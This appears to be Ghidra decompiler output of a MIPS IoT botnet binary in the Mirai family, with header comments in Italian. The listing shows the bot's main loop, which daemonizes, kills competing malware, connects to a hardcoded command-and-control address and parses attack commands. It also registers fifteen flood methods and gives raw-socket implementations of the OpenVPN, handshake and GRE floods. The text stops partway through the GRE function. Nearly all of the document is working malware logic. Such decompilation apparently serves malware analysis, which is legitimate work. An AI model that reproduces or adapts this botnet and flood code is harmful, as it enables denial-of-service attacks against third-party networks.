/*
 * Decompilato con Ghidra 11.4.3
 * Programma: S_mipsel
 * Architettura: MIPS:LE:32:default
 * Filtro funzioni: .*
 */

// Selezione automatica: 71 di 1013 funzioni (stringhe di rete/processi/persistenza/attacco e `main`).

// ---- release_registered_frames @ 00400724 ----

void release_registered_frames(void)

{
  btree_destroy(PTR_004a5304 + -0x6e88);
  btree_destroy(PTR_004a5304 + -0x6e94);
  PTR_004a5304[-0x6e98] = 1;
  return;
}

// ---- main @ 0040078c ----
undefined4 main(int param_1,undefined4 *param_2)

{
  undefined *puVar1;
  undefined *puVar2;
  undefined *__addr;
  undefined *puVar3;
  undefined *puVar4;
  undefined *puVar5;
  undefined1 uVar6;
  ushort uVar7;
  undefined4 uVar8;
  int iVar9;
  size_t sVar10;
  __pid_t _Var11;
  int *piVar12;
  ssize_t sVar13;
  uint uVar14;
  uint uVar15;
  uint uVar16;
  ushort *__buf;
  char cVar17;
  undefined4 uVar18;
  uint *puVar19;
  code *pcVar20;
  sockaddr local_610 [64];
  uint auStack_210 [32];
  uint auStack_190 [32];
  sigset_t sStack_110;
  ushort auStack_90 [16];
  socklen_t local_70;
  undefined1 local_6c;
  undefined1 local_6b;
  void *local_68;
  undefined1 local_64;
  undefined4 local_60;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  ushort local_48 [4];
  ushort *local_40;
  uint *local_3c;
  uint *local_38;
  undefined *local_34;
  code *local_30;
  int local_2c;
  
  defend_binary();
  sigemptyset(&sStack_110);
  sigaddset(&sStack_110,2);
  sigprocmask(1,&sStack_110,(sigset_t *)0x0);
  signal(0x12,(__sighandler_t)0x1);
  signal(5,(__sighandler_t)(PTR___ehdr_start_004a5354 + 0x6264));
  uVar8 = util_local_addr();
  puVar4 = PTR_LOCAL_ADDR_004a53a0;
  puVar2 = PTR_srv_addr_004a5378;
  *(undefined4 *)PTR_LOCAL_ADDR_004a53a0 = uVar8;
  *(undefined4 *)puVar2 = 0x16000002;
  *(undefined4 *)(puVar2 + 4) = 0xb6f0b73;
  table_init();
  puVar2 = PTR_resolve_func_004a535c;
  *(undefined **)PTR_resolve_func_004a535c = PTR___ehdr_start_004a5354 + 0x62e4;
  ensure_single_instance();
  local_40 = auStack_90;
  util_zero(local_40,0x20);
  if ((param_1 == 2) && (iVar9 = util_strlen(param_2[1]), iVar9 < 0x20)) {
    util_strcpy(local_40,param_2[1]);
    uVar18 = param_2[1];
    uVar8 = util_strlen(uVar18);
    util_zero(uVar18,uVar8);
  }
  puVar1 = PTR_LAB_004a5340;
  util_strcpy(*param_2,PTR_LAB_004a5340 + 0x55c0);
  prctl(0xf,puVar1 + 0x55c0);
  puVar1 = PTR_LAB_004a5340;
  sVar10 = util_strlen(PTR_LAB_004a5340 + 0x55cc);
  write(1,puVar1 + 0x55cc,sVar10);
  write(1,PTR_translit_to_tbl_872__004a5400 + -0x76bc,1);
  signal(0x12,(__sighandler_t)0x1);
  _Var11 = fork();
  if (0 < _Var11) {
    return 0;
  }
  puVar19 = (uint *)0x0;
  _Var11 = setsid();
  close(0);
  close(1);
  close(2);
  ioctl_keepalive();
  attack_init();
  local_34 = PTR_translit_to_tbl_872__004a5400 + -0x45c0;
  local_30 = (code *)(PTR___ehdr_start_004a5354 + 0x6284);
LAB_00400a40:
  do {
    while( true ) {
      do {
        local_3c = auStack_190;
        memset(local_3c,0,0x80);
        local_38 = auStack_210;
        memset(local_38,0,0x80);
        puVar5 = PTR_pending_connection_004a5410;
        puVar3 = PTR_fd_ctrl_004a5390;
        puVar1 = PTR_fd_serv_004a5360;
        uVar14 = *(uint *)PTR_fd_ctrl_004a5390;
        if (uVar14 != 0xffffffff) {
          uVar15 = uVar14 + 0x1f;
          if (-1 < (int)uVar14) {
            uVar15 = uVar14;
          }
          auStack_190[(int)uVar15 >> 5] = 1 << (uVar14 & 0x1f);
        }
        if (*(int *)PTR_fd_serv_004a5360 == -1) {
          iVar9 = socket(2,2,0);
          *(int *)puVar1 = iVar9;
          if (iVar9 != -1) {
            local_2c = iVar9;
            uVar14 = fcntl64(iVar9,3,0);
            fcntl64(local_2c,4,uVar14 | 0x80);
            (**(code **)puVar2)();
            __addr = PTR_srv_addr_004a5378;
            iVar9 = *(int *)puVar1;
            *puVar5 = 1;
            connect(iVar9,(sockaddr *)__addr,0x10);
          }
        }
        uVar15 = *(uint *)puVar1;
        uVar14 = uVar15 + 0x1f;
        if (-1 < (int)uVar15) {
          uVar14 = uVar15;
        }
        uVar16 = 1 << (uVar15 & 0x1f);
        iVar9 = (int)uVar14 >> 5;
        if (*puVar5 == '\0') {
          auStack_190[iVar9] = auStack_190[iVar9] | uVar16;
        }
        else {
          auStack_210[iVar9] = auStack_210[iVar9] | uVar16;
        }
        uVar14 = *(uint *)puVar3;
        if ((int)uVar14 < (int)uVar15) {
          uVar14 = uVar15;
        }
        local_50 = 0;
        local_4c = 0;
        local_58 = 10;
        local_54 = 0;
        iVar9 = __select64(uVar14 + 1,local_3c,local_38,0,&local_58);
      } while (iVar9 == -1);
      if (iVar9 == 0) {
        local_610[0]._0_4_ = local_610[0]._0_4_ & 0xffff0000;
        iVar9 = (int)puVar19 % 6;
        puVar19 = (uint *)((int)puVar19 + 1);
        if (iVar9 == 0) {
          local_3c = puVar19;
          send(*(int *)puVar1,local_610,2,0x4000);
          puVar19 = local_3c;
        }
      }
      uVar14 = *(uint *)puVar3;
      if (uVar14 != 0xffffffff) {
        uVar15 = uVar14 + 0x1f;
        if (-1 < (int)uVar14) {
          uVar15 = uVar14;
        }
        if ((1 << (uVar14 & 0x1f) & auStack_190[(int)uVar15 >> 5]) != 0) {
          local_70 = 0x10;
          accept(uVar14,local_610,&local_70);
          huawei_kill();
          nvr_scanner_kill();
          attack_kill_all();
          kill(-_Var11,9);
          exit(0);
        }
      }
      uVar14 = *(uint *)puVar1;
      if (*puVar5 == '\0') goto LAB_00400e10;
      *puVar5 = 0;
      uVar15 = uVar14 + 0x1f;
      if (-1 < (int)uVar14) {
        uVar15 = uVar14;
      }
      pcVar20 = local_30;
      if ((1 << (uVar14 & 0x1f) & auStack_210[(int)uVar15 >> 5]) == 0) goto LAB_00400d08;
      local_70 = 0;
      local_610[0].sa_family = 4;
      local_610[0].sa_data[0] = '\0';
      local_610[0].sa_data[1] = '\0';
      getsockopt(uVar14,0xffff,0x1007,&local_70,(socklen_t *)local_610);
      if (local_70 == 0) break;
      close(*(int *)puVar1);
      *(undefined4 *)puVar1 = 0xffffffff;
      uVar14 = rand_next();
      sleep(uVar14 % 10 + 1);
    }
    uVar6 = util_strlen(local_40);
    local_48[0] = CONCAT11(local_48[0]._1_1_,uVar6);
    uVar8 = util_local_addr();
    iVar9 = *(int *)puVar1;
    *(undefined4 *)puVar4 = uVar8;
    send(iVar9,local_34,4,0x4000);
    send(*(int *)puVar1,local_48,1,0x4000);
  } while ((char)local_48[0] == '\0');
  uVar8 = *(undefined4 *)puVar1;
  __buf = local_40;
  pcVar20 = (code *)PTR_send_004a5418;
  cVar17 = (char)local_48[0];
  goto LAB_00400e00;
LAB_00400e10:
  if (uVar14 == 0xffffffff) goto LAB_00400a40;
  uVar15 = uVar14 + 0x1f;
  if (-1 < (int)uVar14) {
    uVar15 = uVar14;
  }
  if ((1 << (uVar14 & 0x1f) & auStack_190[(int)uVar15 >> 5]) == 0) goto LAB_00400a40;
  __buf = local_48;
  piVar12 = __errno_location();
  *piVar12 = 0;
  sVar13 = recv(*(int *)puVar1,__buf,2,0x4002);
  if (sVar13 != -1) {
    if (sVar13 == 0) goto LAB_00400e98;
    uVar7 = local_48[0] << 8 | local_48[0] >> 8;
    if (local_48[0] == 0) {
      uVar8 = *(undefined4 *)puVar1;
      cVar17 = '\x02';
      pcVar20 = (code *)PTR_recv_004a5434;
LAB_00400e00:
      (*pcVar20)(uVar8,__buf,cVar17,0x4000);
      goto LAB_00400a40;
    }
    local_48[0] = uVar7;
    if (0x400 < uVar7) {
      close(*(int *)puVar1);
      *(undefined4 *)puVar1 = 0xffffffff;
    }
    *piVar12 = 0;
    sVar13 = recv(*(int *)puVar1,local_610,(uint)local_48[0],0x4002);
    if (sVar13 != -1) {
      if (sVar13 != 0) {
        recv(*(int *)puVar1,__buf,2,0x4000);
        sVar10 = (local_48[0] & 0xff) << 8 | (uint)(local_48[0] >> 8);
        if (1 < sVar10) {
          sVar10 = sVar10 - 2 & 0xffff;
        }
        local_48[0] = (ushort)sVar10;
        recv(*(int *)puVar1,local_610,sVar10,0x4000);
        iVar9 = attack_parse(local_610,local_48[0],&local_70);
        if (iVar9 == 0) {
          attack_start(local_70,local_6c,local_6b,local_68,local_64,local_60);
          free(local_68);
        }
        goto LAB_00400a40;
      }
      goto LAB_00400e98;
    }
  }
  if ((*piVar12 == 0xb) || (*piVar12 == 4)) goto LAB_00400a40;
LAB_00400e98:
  pcVar20 = (code *)(PTR___ehdr_start_004a5354 + 0x6284);
LAB_00400d08:
  (*pcVar20)();
  goto LAB_00400a40;
}

// ---- deregister_tm_clones @ 004010a0 ----
void deregister_tm_clones(void)

{
  return;
}

// ---- register_tm_clones @ 004010d8 ----
void register_tm_clones(void)

{
  return;
}

// ---- add_attack @ 004011d0 ----

void add_attack(undefined1 param_1,undefined4 param_2)

{
  byte bVar1;
  undefined *puVar2;
  undefined *puVar3;
  undefined4 *puVar4;
  void *pvVar5;
  
  puVar4 = (undefined4 *)calloc(1,8);
  *puVar4 = param_2;
  *(undefined1 *)(puVar4 + 1) = param_1;
  puVar3 = PTR_methods_004a5454;
  puVar2 = PTR_methods_len_004a5450;
  pvVar5 = realloc(*(void **)PTR_methods_004a5454,((byte)*PTR_methods_len_004a5450 + 1) * 4);
  bVar1 = *puVar2;
  *(void **)puVar3 = pvVar5;
  *puVar2 = bVar1 + 1;
  *(undefined4 **)((int)pvVar5 + (uint)bVar1 * 4) = puVar4;
  return;
}

// ---- attack_init @ 00401270 ----

undefined4 attack_init(void)

{
  add_attack(1,PTR_attack_udp_vse_004a545c);
  add_attack(4,PTR_attack_udp_plain_004a5460);
  add_attack(9,PTR_attack_tcpstream_004a5464);
  add_attack(2,PTR_attack_tcp_syn_004a5468);
  add_attack(3,PTR_attack_tcp_ack_004a546c);
  add_attack(5,PTR_attack_udphex_004a5470);
  add_attack(6,PTR_attack_tcpsack_004a5474);
  add_attack(10,PTR_attack_handshake_004a5478);
  add_attack(7,PTR_attack_udprand_004a547c);
  add_attack(8,PTR_attack_socket_004a5480);
  add_attack(0xb,PTR_attack_tcppsh_004a5484);
  add_attack(0xd,PTR_attack_wraflood_004a5488);
  add_attack(0xc,PTR_attack_udp_custom_004a548c);
  add_attack(0xe,PTR_attack_gre_ip_004a5490);
  add_attack(0xf,PTR_attack_udp_openvpn_004a5494);
  return 1;
}

// ---- attack_kill_all @ 004013d0 ----

void attack_kill_all(void)

{
  int *piVar1;
  int *piVar2;
  
  piVar2 = (int *)(PTR_attack_ongoing_004a5498 + 0xc);
  piVar1 = (int *)PTR_attack_ongoing_004a5498;
  do {
    if (*piVar1 != 0) {
      kill(*piVar1,9);
    }
    *piVar1 = 0;
    piVar1 = piVar1 + 1;
  } while (piVar1 != piVar2);
  return;
}

// ---- attack_start @ 00401430 ----

void attack_start(uint param_1,uint param_2,undefined4 param_3,undefined4 param_4,undefined1 param_5
                 ,undefined4 param_6)

{
  __pid_t _Var1;
  int iVar2;
  undefined4 *puVar3;
  
  _Var1 = fork();
  *(__pid_t *)PTR_pid1_004a549c = _Var1;
  if ((_Var1 == -1) || (0 < _Var1)) {
    return;
  }
  _Var1 = fork();
  *(__pid_t *)PTR_pid2_004a54a0 = _Var1;
  if (_Var1 != -1) {
    if (_Var1 == 0) {
      sleep(param_1);
      _Var1 = getppid();
      kill(_Var1,9);
    }
    else {
      iVar2 = 0;
      do {
        if ((int)(uint)(byte)*PTR_methods_len_004a5450 <= iVar2) goto LAB_0040150c;
        puVar3 = *(undefined4 **)(*(int *)PTR_methods_004a5454 + iVar2 * 4);
        iVar2 = iVar2 + 1;
      } while (*(byte *)(puVar3 + 1) != param_2);
      (*(code *)*puVar3)(param_3,param_4,param_5,param_6);
LAB_0040150c:
      sleep(5);
    }
  }
  exit(0);
}

// ---- attack_get_opt_str @ 0040157c ----

undefined4 attack_get_opt_str(uint param_1,undefined4 *param_2,uint param_3,undefined4 param_4)

{
  uint uVar1;
  
  uVar1 = 0;
  while( true ) {
    if (param_1 <= uVar1) {
      return param_4;
    }
    if (*(byte *)(param_2 + 1) == param_3) break;
    uVar1 = uVar1 + 1;
    param_2 = param_2 + 2;
  }
  return *param_2;
}

// ---- attack_get_opt_int @ 004015b8 ----

undefined4 attack_get_opt_int(void)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 in_a3;
  
  iVar1 = attack_get_opt_str();
  if (iVar1 != 0) {
    uVar2 = __isoc23_strtol(iVar1,0,10);
    return uVar2;
  }
  return in_a3;
}

// ---- attack_get_opt_ip @ 00401614 ----

in_addr_t attack_get_opt_ip(void)

{
  char *__cp;
  in_addr_t iVar1;
  in_addr_t in_a3;
  
  __cp = (char *)attack_get_opt_str();
  if (__cp != (char *)0x0) {
    iVar1 = inet_addr(__cp);
    return iVar1;
  }
  return in_a3;
}

// ---- attack_parse @ 004016f4 ----

undefined4 attack_parse(uint *param_1,uint param_2,int *param_3)

{
  byte bVar1;
  uint uVar2;
  undefined2 *puVar3;
  void *pvVar4;
  undefined4 *puVar5;
  uint uVar6;
  undefined4 uVar7;
  undefined4 *puVar8;
  undefined1 *puVar9;
  int iVar10;
  uint uVar11;
  undefined1 *puVar12;
  
  if (param_2 < 4) {
    return 0xffffffff;
  }
  uVar2 = *param_1;
  *param_3 = (((uVar2 >> 0x10) << 0x18 | (uVar2 >> 0x18) << 0x10) >> 0x10) +
             ((uVar2 & 0xff) << 8 | uVar2 >> 8 & 0xff) * 0x10000;
  if (param_2 != 4) {
    *(char *)(param_3 + 1) = (char)param_1[1];
    puVar8 = (undefined4 *)((int)param_1 + 6);
    if (param_2 != 5) {
      uVar2 = (uint)*(byte *)((int)param_1 + 5);
      param_2 = param_2 - 6;
      *(byte *)((int)param_3 + 5) = *(byte *)((int)param_1 + 5);
      if ((uVar2 != 0) && (uVar11 = uVar2 * 5, uVar11 <= param_2)) {
        puVar3 = (undefined2 *)calloc(uVar2,0x18);
        uVar6 = 0;
        param_3[2] = (int)puVar3;
        puVar5 = puVar8;
        do {
          uVar7 = *puVar5;
          uVar6 = uVar6 + 1;
          *puVar3 = 2;
          *(undefined4 *)(puVar3 + 8) = uVar7;
          *(undefined4 *)(puVar3 + 2) = uVar7;
          *(undefined1 *)(puVar3 + 10) = *(undefined1 *)(puVar5 + 1);
          puVar3 = puVar3 + 0xc;
          puVar5 = (undefined4 *)((int)puVar5 + 5);
        } while (uVar6 < uVar2);
        if (param_2 != uVar11) {
          bVar1 = *(byte *)(uVar11 + (int)puVar8);
          *(byte *)(param_3 + 3) = bVar1;
          if (bVar1 == 0) {
            return 0;
          }
          iVar10 = param_2 + uVar2 * -5 + -1;
          puVar9 = (undefined1 *)((int)puVar8 + uVar11 + 1);
          pvVar4 = calloc((uint)bVar1,8);
          uVar2 = 0;
          param_3[4] = (int)pvVar4;
          while( true ) {
            if (*(byte *)(param_3 + 3) <= uVar2) {
              return 0;
            }
            if (iVar10 == 0) break;
            puVar8 = (undefined4 *)(param_3[4] + uVar2 * 8);
            *(undefined1 *)(puVar8 + 1) = *puVar9;
            if (iVar10 == 1) break;
            uVar11 = (uint)(byte)puVar9[1];
            puVar12 = puVar9 + 2;
            if (iVar10 - 2U < uVar11) break;
            puVar9 = puVar12 + uVar11;
            pvVar4 = calloc(uVar11 + 1,1);
            *puVar8 = pvVar4;
            iVar10 = (iVar10 - 2U) - uVar11;
            uVar2 = uVar2 + 1;
            util_memcpy(pvVar4,puVar12,uVar11);
          }
        }
        free((void *)param_3[2]);
        free_opts(param_3[4],(char)param_3[3]);
      }
    }
  }
  return 0xffffffff;
}

// ---- attack_udp_openvpn @ 004019f4 ----

void attack_udp_openvpn(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  ushort uVar1;
  void *pvVar2;
  uint uVar3;
  int __fd;
  size_t sVar4;
  byte *pbVar5;
  ushort uVar6;
  int iVar7;
  sockaddr local_58;
  sockaddr local_48;
  sockaddr *local_38;
  sockaddr *local_34;
  int local_30;
  
  pvVar2 = calloc(param_1,4);
  uVar3 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar1 = attack_get_opt_int(param_3,param_4,6,0xffff);
  if (uVar1 == 0xffff) {
    uVar1 = rand_next();
  }
  else {
    uVar1 = uVar1 << 8 | uVar1 >> 8;
  }
  local_38 = &local_48;
  pbVar5 = (byte *)(param_2 + 0x14);
  local_34 = &local_58;
  iVar7 = 0;
  uVar6 = (ushort)((uVar3 & 0xff) << 8) | (ushort)(uVar3 >> 8) & 0xff;
  while( true ) {
    if ((int)param_1 <= iVar7) {
      local_38 = (sockaddr *)PTR_openvpn_004a54c0;
      do {
        for (sVar4 = 0; param_1 != sVar4; sVar4 = sVar4 + 1) {
          send(*(int *)((int)pvVar2 + sVar4 * 4),local_38,0x36,0x4000);
        }
      } while( true );
    }
    __fd = socket(2,1,0);
    *(int *)((int)pvVar2 + iVar7 * 4) = __fd;
    if (__fd == -1) break;
    local_48.sa_family = 2;
    local_48.sa_data[2] = '\0';
    local_48.sa_data[3] = '\0';
    local_48.sa_data[4] = '\0';
    local_48.sa_data[5] = '\0';
    local_48.sa_data._0_2_ = uVar1;
    bind(__fd,local_38,0x10);
    uVar3 = *(uint *)(pbVar5 + -4);
    local_58.sa_family = 2;
    local_58.sa_data._0_2_ = uVar6;
    if (*pbVar5 < 0x20) {
      local_30 = (((uVar3 >> 0x10) << 0x18 | (uVar3 >> 0x18) << 0x10) >> 0x10) +
                 ((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) * 0x10000;
      uVar3 = rand_next();
      uVar3 = (uVar3 >> (*pbVar5 & 0x1f)) + local_30;
      uVar3 = (((uVar3 >> 0x10) << 0x18 | (uVar3 >> 0x18) << 0x10) >> 0x10) +
              ((uVar3 & 0xff) << 8 | uVar3 >> 8 & 0xff) * 0x10000;
    }
    iVar7 = iVar7 + 1;
    pbVar5 = pbVar5 + 0x18;
    local_58.sa_data._2_4_ = uVar3;
    connect(__fd,local_34,0x10);
  }
  exit(1);
}

// ---- attack_handshake @ 00401bec ----

void attack_handshake(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  int iVar1;
  sockaddr *__addr;
  undefined *puVar2;
  char cVar3;
  ushort uVar4;
  undefined2 uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  int __fd;
  int iVar11;
  uint *puVar12;
  undefined1 *puVar13;
  undefined4 uVar14;
  undefined1 *unaff_s4;
  code *pcVar15;
  void *__buf;
  undefined8 uVar16;
  undefined8 uVar17;
  undefined1 auStack_1a0 [20];
  ushort local_18c;
  uint local_180;
  sockaddr sStack_a0;
  sockaddr local_90;
  socklen_t local_80;
  int local_7c;
  void *local_78;
  void *local_74;
  uint local_70;
  uint local_6c;
  uint local_68;
  uint local_64;
  uint local_60;
  uint local_5c;
  undefined4 local_58;
  undefined4 local_54;
  uint local_50;
  uint local_4c;
  int local_48;
  uint local_44;
  undefined1 *local_40;
  sockaddr *local_3c;
  sockaddr *local_38;
  socklen_t *local_34;
  uint local_30;
  uint local_2c;
  
  local_78 = calloc(param_1,0x10);
  local_74 = calloc(param_1,4);
  uVar6 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  local_6c = attack_get_opt_int(param_3,param_4,0xb,0);
  local_68 = attack_get_opt_int(param_3,param_4,0xc,1);
  local_64 = attack_get_opt_int(param_3,param_4,0xd,1);
  local_60 = attack_get_opt_int(param_3,param_4,0xe,0);
  local_5c = attack_get_opt_int(param_3,param_4,0xf,0);
  local_58 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar10 = attack_get_opt_int(param_3,param_4,0,0x300);
  local_54 = attack_get_opt_int(param_3,param_4,1,1);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
    } while( true );
  }
  local_7c = 1;
  iVar11 = setsockopt(__fd,0,3,&local_7c,4);
  pcVar15 = (code *)PTR_close_004a5364;
  if (iVar11 == -1) {
    do {
      (*pcVar15)(__fd);
      __fd = 1;
      pcVar15 = (code *)PTR_sleep_004a5368;
    } while( true );
  }
  local_3c = &local_90;
  local_50 = uVar6 & 0xff;
  local_70 = uVar7 & 0xffff;
  local_4c = uVar8 & 0xff;
  local_38 = &sStack_a0;
  local_48 = (int)cVar3;
  local_44 = uVar9 & 0xffff;
  local_30 = (uVar9 & 0xff) << 8 | uVar9 >> 8 & 0xff;
  local_34 = &local_80;
  local_7c = 0;
  do {
    if ((int)param_1 <= local_7c) {
      uVar6 = iVar10 + 0x14;
      cVar3 = (char)local_54;
      do {
        for (local_7c = 0; local_7c < (int)param_1; local_7c = local_7c + 1) {
          __buf = *(void **)((int)local_74 + local_7c * 4);
          if (local_70 == 0xffff) {
            uVar5 = rand_next();
            *(undefined2 *)((int)__buf + 4) = uVar5;
          }
          if (cVar3 != '\0') {
            rand_str((int)__buf + 0x28,iVar10);
          }
          *(undefined2 *)((int)__buf + 10) = 0;
          uVar5 = checksum_generic(__buf,0x14);
          *(undefined2 *)((int)__buf + 10) = uVar5;
          *(undefined2 *)((int)__buf + 0x24) = 0;
          uVar8 = *(uint *)((int)local_78 + local_7c * 0x10 + 4);
          *(uint *)((int)local_78 + local_7c * 0x10 + 4) = uVar8 + 1;
          uVar7 = *(uint *)((int)local_78 + local_7c * 0x10 + 8);
          *(uint *)((int)__buf + 0x18) = (uVar8 & 0xff) << 8 | uVar8 >> 8 & 0xff;
          *(uint *)((int)__buf + 0x1c) = (uVar7 & 0xff) << 8 | uVar7 >> 8 & 0xff;
          uVar5 = checksum_tcpudp(__buf,(int)__buf + 0x14,(uVar6 & 0xff) << 8 | uVar6 >> 8 & 0xff,
                                  uVar6);
          *(undefined2 *)((int)__buf + 0x24) = uVar5;
          __addr = (sockaddr *)(param_2 + local_7c * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)__buf + 0x16);
          sendto(__fd,__buf,iVar10 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
LAB_00401f14:
    iVar11 = socket(2,2,0);
    if (iVar11 != -1) {
      uVar6 = fcntl64(iVar11,3,0);
      fcntl64(iVar11,4,uVar6 | 0x80);
      local_90.sa_family = 2;
      iVar1 = param_2 + local_7c * 0x18;
      uVar6 = *(uint *)(iVar1 + 0x10);
      if (*(byte *)(iVar1 + 0x14) < 0x20) {
        uVar7 = rand_next();
        uVar6 = (uVar7 >> (*(byte *)(param_2 + local_7c * 0x18 + 0x14) & 0x1f)) +
                (((uVar6 >> 0x10) << 0x18 | (uVar6 >> 0x18) << 0x10) >> 0x10) +
                ((uVar6 & 0xff) << 8 | uVar6 >> 8 & 0xff) * 0x10000;
        uVar6 = (((uVar6 >> 0x10) << 0x18 | (uVar6 >> 0x18) << 0x10) >> 0x10) +
                ((uVar6 & 0xff) << 8 | uVar6 >> 8 & 0xff) * 0x10000;
      }
      uVar4 = (ushort)local_30;
      local_90.sa_data._2_4_ = uVar6;
      if (local_44 == 0xffff) {
        uVar4 = rand_next();
      }
      local_90.sa_data._0_2_ = uVar4;
      connect(iVar11,local_3c,0x10);
      uVar16 = __time64(0);
      local_40 = auStack_1a0;
      do {
        local_80 = 0x10;
        uVar6 = recvfrom(__fd,local_40,0x100,0x4000,local_38,local_34);
        if (uVar6 == 0xffffffff) {
          return;
        }
        if (((sStack_a0.sa_data._2_4_ == local_90.sa_data._2_4_) && (0x28 < uVar6)) &&
           ((undefined1 *)(uint)local_18c == (undefined1 *)(uint)(ushort)local_90.sa_data._0_2_)) {
          if ((local_180 & 0x1200) == 0x1200) {
            uVar8 = iVar10 + 0x28;
            uVar6 = *(uint *)(unaff_s4 + 4);
            uVar7 = *(uint *)(unaff_s4 + 8);
            uVar5 = *(undefined2 *)(unaff_s4 + 2);
            puVar12 = (uint *)((int)local_78 + local_7c * 0x10);
            local_2c._0_1_ = local_90.sa_data[2];
            local_2c._1_1_ = local_90.sa_data[3];
            local_2c._2_1_ = local_90.sa_data[4];
            local_2c._3_1_ = local_90.sa_data[5];
            uVar6 = (((uVar6 >> 0x10) << 0x18 | (uVar6 >> 0x18) << 0x10) >> 0x10) +
                    ((uVar6 & 0xff) << 8 | uVar6 >> 8 & 0xff) * 0x10000;
            uVar7 = (((uVar7 >> 0x10) << 0x18 | (uVar7 >> 0x18) << 0x10) >> 0x10) +
                    ((uVar7 & 0xff) << 8 | uVar7 >> 8 & 0xff) * 0x10000;
            *puVar12 = local_90.sa_data._2_4_;
            *(undefined2 *)((int)puVar12 + 0xe) = local_90.sa_data._0_2_;
            iVar11 = local_7c * 4;
            puVar12[1] = uVar6;
            puVar12[2] = uVar7;
            *(undefined2 *)(puVar12 + 3) = uVar5;
            local_40 = (undefined1 *)(uint)(ushort)local_90.sa_data._0_2_;
            puVar13 = (undefined1 *)malloc(uVar8);
            unaff_s4 = puVar13 + 0x14;
            *(ushort *)(puVar13 + 2) = (ushort)((uVar8 & 0xff) << 8) | (ushort)(uVar8 >> 8) & 0xff;
            *puVar13 = 0x45;
            *(undefined1 **)((int)local_74 + iVar11) = puVar13;
            puVar13[1] = (char)local_50;
            *(ushort *)(puVar13 + 4) =
                 (ushort)((local_70 & 0xff) << 8) | (ushort)(local_70 >> 8) & 0xff;
            puVar13[8] = (char)local_4c;
            if (local_48 != 0) {
              *(undefined2 *)(puVar13 + 6) = 0x40;
            }
            *(uint *)(puVar13 + 0x10) = local_2c;
            puVar13[9] = 6;
            puVar2 = PTR_LOCAL_ADDR_004a53a0;
            *(short *)(puVar13 + 0x16) = (short)local_40;
            *(undefined2 *)(puVar13 + 0x14) = uVar5;
            *(uint *)(puVar13 + 0x18) = uVar7;
            uVar14 = *(undefined4 *)puVar2;
            *(uint *)(puVar13 + 0x1c) = uVar6;
            *(undefined4 *)(puVar13 + 0xc) = uVar14;
            *(ushort *)(puVar13 + 0x20) = *(ushort *)(puVar13 + 0x20) & 0xee0f | 0x1180;
            uVar5 = rand_next();
            *(undefined2 *)(puVar13 + 0x22) = uVar5;
            puVar13[0x21] =
                 (byte)((local_5c & 1) << 1) | (byte)local_58 & 1 | (byte)((local_60 & 1) << 2) |
                 (byte)((local_64 & 1) << 3) | (byte)((local_68 & 1) << 4) |
                 (byte)((local_6c & 1) << 5) | puVar13[0x21] & 0xc0;
            rand_str(puVar13 + 0x28,iVar10);
            break;
          }
          if ((local_180 & 0x500) != 0) goto LAB_00401f04;
        }
        uVar17 = __time64(0);
        uVar8 = (uint)uVar17 - (int)uVar16;
        uVar7 = (uint)((uint)uVar17 < uVar8);
        uVar6 = (int)((ulonglong)uVar17 >> 0x20) - (int)((ulonglong)uVar16 >> 0x20);
        if ((0 < (int)(uVar6 - uVar7)) || ((uVar6 == uVar7 && (10 < uVar8)))) goto LAB_00401f04;
      } while( true );
    }
    local_7c = local_7c + 1;
  } while( true );
LAB_00401f04:
  close(iVar11);
  goto LAB_00401f14;
}

// ---- attack_gre_ip @ 004023e8 ----

void attack_gre_ip(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  undefined1 uVar1;
  undefined1 uVar2;
  char cVar3;
  ushort uVar4;
  short sVar5;
  undefined2 uVar6;
  uint uVar7;
  int __fd;
  int iVar8;
  undefined4 uVar9;
  sockaddr *__addr;
  undefined1 *puVar10;
  uint uVar11;
  void *__buf;
  uint uVar12;
  int local_58 [2];
  int local_50;
  void *local_4c;
  uint local_48;
  uint local_44;
  int local_40;
  int local_3c;
  size_t local_38;
  int local_34;
  undefined1 *local_30;
  
  local_4c = calloc(param_1,4);
  uVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar4 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  local_48 = attack_get_opt_int(param_3,param_4,6,0xffff);
  local_44 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,0,0x200);
  local_3c = attack_get_opt_int(param_3,param_4,1,1);
  local_40 = attack_get_opt_int(param_3,param_4,0x13,0);
  local_50 = attack_get_opt_int(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_004a53a0);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_58[0] = 1;
    iVar8 = setsockopt(__fd,0,3,local_58,4);
    if (iVar8 != -1) {
      local_48 = local_48 & 0xffff;
      uVar12 = uVar7 & 0xffff;
      local_58[0] = 0;
      local_44 = local_44 & 0xffff;
      local_40 = (int)(char)local_40;
      local_38 = CONCAT22(local_38._2_2_,
                          (ushort)((uVar12 + 0x34 & 0xff) << 8) |
                          (ushort)(uVar12 + 0x34 >> 8) & 0xff);
      local_34 = CONCAT22(local_34._2_2_,
                          (ushort)((uVar12 + 0x1c & 0xff) << 8) |
                          (ushort)(uVar12 + 0x1c >> 8) & 0xff);
      while (local_58[0] < (int)param_1) {
        local_30 = (undefined1 *)local_58[0];
        puVar10 = (undefined1 *)calloc(0x5e6,4);
        puVar10[1] = uVar1;
        puVar10[8] = uVar2;
